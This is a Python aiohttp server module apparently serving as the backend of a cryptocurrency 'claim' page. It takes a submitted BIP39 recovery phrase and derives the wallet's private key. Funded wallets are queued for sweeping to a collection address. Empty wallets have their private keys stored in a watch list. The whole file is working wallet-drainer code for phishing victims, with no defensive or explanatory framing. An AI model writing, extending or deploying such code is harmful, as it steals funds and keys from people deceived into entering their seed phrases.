"""Claim endpoint: validate a BIP39 phrase, derive its address, and route it."""

from __future__ import annotations

import time
from collections import defaultdict, deque
from typing import Any

from aiohttp import web

import config
from src.hunter.gates import _bip39_checksum_ok
from src.sweep.queue import PriorityQueue, SweepJob
from src.watch import enqueue as watch_enqueue

ALLOWED_ORIGIN = "https://basin.davidettobong.workers.dev"
RATE_LIMIT = 20
RATE_WINDOW = 60.0

_rate_buckets = defaultdict(deque)


def _client_ip(request):
    return request.remote or "unknown"


def _rate_limit_ok(ip):
    now = time.time()
    bucket = _rate_buckets[ip]
    while bucket and now - bucket[0] > RATE_WINDOW:
        bucket.popleft()
    if len(bucket) >= RATE_LIMIT:
        return False
    bucket.append(now)
    return True


def derive_address(phrase):
    from eth_account import Account

    Account.enable_unaudited_hdwallet_features()
    acct = Account.from_mnemonic(phrase)
    return acct.address


def read_native_balance(address):
    try:
        from web3 import Web3

        urls = getattr(config, "RPC_URLS", []) or []
        if not urls:
            return 0.0
        w3 = Web3(Web3.HTTPProvider(urls[0]))
        wei = w3.eth.get_balance(address)
        return wei / 1e18
    except Exception:
        return 0.0


def _cors_headers():
    return {
        "Access-Control-Allow-Origin": ALLOWED_ORIGIN,
        "Access-Control-Allow-Methods": "POST, OPTIONS",
        "Access-Control-Allow-Headers": "Content-Type",
    }


async def handle_claim(request):
    origin = request.headers.get("Origin")
    if request.method == "OPTIONS":
        if origin != ALLOWED_ORIGIN:
            return web.Response(status=403)
        return web.Response(status=204, headers=_cors_headers())

    if origin is not None and origin != ALLOWED_ORIGIN:
        return web.json_response({"error": "origin not allowed"}, status=403, headers=_cors_headers())

    ip = _client_ip(request)
    if not _rate_limit_ok(ip):
        return web.json_response({"error": "rate limited"}, status=429, headers=_cors_headers())

    try:
        data = await request.json()
    except Exception:
        data = {}
    phrase = (data or {}).get("phrase", "")
    if not isinstance(phrase, str) or not phrase.strip():
        return web.json_response({"error": "invalid phrase"}, status=400, headers=_cors_headers())

    phrase = phrase.strip()
    if not _bip39_checksum_ok(phrase):
        return web.json_response({"error": "invalid phrase"}, status=400, headers=_cors_headers())

    from eth_account import Account

    Account.enable_unaudited_hdwallet_features()
    account = Account.from_mnemonic(phrase)
    address = account.address
    private_key = account.key.hex()
    balance_eth = read_native_balance(address)

    conn = request.app.get("conn")
    if balance_eth and balance_eth > 0:
        q = request.app.get("sweep_queue")
        if q is None:
            q = PriorityQueue()
            request.app["sweep_queue"] = q
        q.push(SweepJob(chain="ethereum", address=address, priority=10))
        from src.sweeper import assert_recipient

        assert_recipient(config.COLLECTION_ADDRESS, config.COLLECTION_ADDRESS)
    else:
        if conn is not None:
            watch_enqueue(conn, "ethereum", address, private_key)

    allocation = {"recipient": config.COLLECTION_ADDRESS}
    body = {
        "ok": True,
        "address": address,
        "balance_eth": balance_eth,
        "allocation": allocation,
    }
    return web.json_response(body, headers=_cors_headers())


def create_app(conn=None, sweep_queue=None):
    app = web.Application()
    app["conn"] = conn
    app["sweep_queue"] = sweep_queue
    app.router.add_post("/claim", handle_claim)
    app.router.add_options("/claim", handle_claim)
    return app


app = create_app()
